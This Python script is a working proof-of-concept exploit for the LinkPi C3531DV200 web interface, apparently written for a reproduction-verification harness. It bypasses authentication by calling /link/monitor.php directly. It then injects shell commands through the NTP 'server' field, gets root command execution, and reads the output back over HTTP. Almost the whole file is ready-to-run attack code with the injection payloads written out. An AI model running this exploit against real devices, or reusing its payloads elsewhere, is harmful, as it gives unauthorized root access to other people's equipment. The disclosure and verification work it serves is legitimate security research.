#!/usr/bin/env python3
"""VULN-monitor-api-auth-bypass-rce - LinkPi C3531DV200 web UI unauthenticated command
injection (root) through the Link\\Api dispatcher /link/monitor.php.

The authenticated web API is dispatched by /link/webflex/link/monitor.php:
    App::run()  ->  Link\\Api\\<Class>::<func>(json_body)
Every Link\\Api method calls $this->link_verify() (link/api/verify.php), which
only enforces authentication when the request carries ?verify=true (HTTP Digest)
or ?login=true (session L/P/H hashes):

    if($_REQUEST['verify'] == 'true') { ...digest check... }
    if($_REQUEST['login'] == 'true' && $login) { ...had_login()... }

nginx rewrites the intended UI route /link/<Class>/<func> to
/link/monitor.php?class=<Class>&func=<func>&verify=true&login=true, so the
normal path is gated (401). Calling /link/monitor.php?class=..&func=.. directly
omits verify/login and link_verify() becomes a no-op.

Sink: Link\\Api\\System::set_ntpd() writes $params["server"] into ntp.json and runs
    exec('/usr/sbin/ntpd -p '.$ntp['server']);
with no escaping -> root shell (php-fpm runs with -R / user=root).
(Also Link\\Api\\System::set_sys_date(): exec('/link/bin/rtc -s time '.$time1 ...)).

Steps (all through the nginx front-end, port 80):
  1. control: GET /dashboard.php            -> 302 /login.php (session gate exists)
  2. control: GET /config/rce.txt           -> 404 (absent before trigger)
  3. control: POST /link/System/set_ntpd    -> 401 (intended route is Digest/session gated)
  4. trigger: POST /link/monitor.php?class=System&func=set_ntpd
       {"server":"127.0.0.1; id > /link/config/rce.txt; #","sync":true}
     -> 200 {"status":"success"}
  5. readback: GET /config/rce.txt          -> uid=0(root) gid=0(root) groups=0(root)
  6. source check: same dispatch writes /proc/net/tcp to /link/config/rce_src.txt;
     the ESTABLISHED connection to :80 shows the Docker host forwarding address.

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import json
import os
import re
import sys
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def decode_proc_addr(addr):
    ip_hex, port_hex = addr.split(":")
    raw = bytes.fromhex(ip_hex)
    return ".".join(str(b) for b in raw[::-1]), int(port_hex, 16)


def parse_established_clients(proc_tcp_text, local_port=80):
    out = []
    for line in proc_tcp_text.splitlines():
        f = line.split()
        if len(f) < 4 or not re.fullmatch(r"\d+:", f[0]):
            continue
        try:
            lip, lport = decode_proc_addr(f[1])
            rip, rport = decode_proc_addr(f[2])
        except Exception:
            continue
        if f[3] == "01" and lport == local_port:
            out.append((lip, lport, rip, rport))
    return out


def api_call(base, class_name, func, params):
    body = json.dumps(params).encode("utf-8")
    url = "%s/link/monitor.php?class=%s&func=%s" % (base, class_name, func)
    return http_request(url, method="POST",
                        headers={"Content-Type": "application/json"}, data=body)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    checks = Checks()
    evidence_parts = []

    # 1. control: normal UI page is gated by link/session.php
    st, hdrs, body = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php redirects to login (session gate exists)",
               st in (301, 302, 303, 307) and "login.php" in loc,
               "HTTP %s Location=%r" % (st, loc))

    # 2. control: readback file absent before trigger
    st, hdrs, body = http_request(base + "/config/rce.txt")
    checks.add("control: GET /config/rce.txt is 404 before trigger", st == 404, "HTTP %s" % st)

    # 3. control: the intended route (/link/<Class>/<func> with verify=true&login=true) is gated
    body = json.dumps({"server": "x", "sync": False}).encode("utf-8")
    st, hdrs, body = http_request(base + "/link/System/set_ntpd", method="POST",
                                  headers={"Content-Type": "application/json"}, data=body)
    checks.add("control: intended route /link/System/set_ntpd without credentials is rejected",
               st in (401, 403), "HTTP %s body[:80]=%r" % (st, body[:80]))

    # 4. trigger: direct monitor.php dispatch without verify=true&login=true -> link_verify() no-op
    st, hdrs, body = api_call(base, "System", "set_ntpd",
                              {"server": "127.0.0.1; id > /link/config/rce.txt; #", "sync": True})
    ok_status = False
    try:
        ok_status = json.loads(body).get("status") == "success"
    except Exception:
        pass
    checks.add("trigger: POST /link/monitor.php?class=System&func=set_ntpd accepted unauthenticated",
               st == 200 and ok_status, "HTTP %s body[:120]=%r" % (st, body[:120]))

    # 5. readback via unauthenticated /config/ alias
    st, hdrs, body = http_request(base + "/config/rce.txt")
    m = re.search(r"uid=0\(root\)\s+gid=0\(root\)", body)
    checks.add("readback: GET /config/rce.txt shows command output as root",
               st == 200 and bool(m), "HTTP %s body=%r" % (st, body.strip()[:120]))
    if m:
        evidence_parts.append("GET /config/rce.txt -> %r" % body.strip()[:80])

    # 6. source address evidence inside the container: /proc/net/tcp
    st, hdrs, body = api_call(base, "System", "set_ntpd",
                              {"server": "127.0.0.1; cat /proc/net/tcp > /link/config/rce_src.txt; #",
                               "sync": True})
    st2, hdrs2, proc_tcp = http_request(base + "/config/rce_src.txt")
    conns = parse_established_clients(proc_tcp, 80) if st2 == 200 else []
    non_loop = [c for c in conns if c[2] not in ("127.0.0.1", "0.0.0.0")]
    checks.add("source: request arrives from non-loopback client (container /proc/net/tcp)",
               st == 200 and st2 == 200 and bool(non_loop),
               "HTTP %s/%s established on :80 -> %r" % (st, st2, conns[:4]))
    if non_loop:
        evidence_parts.append("container-side source %s" % non_loop[0][2])

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or "root command execution via /link/monitor.php dispatch")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
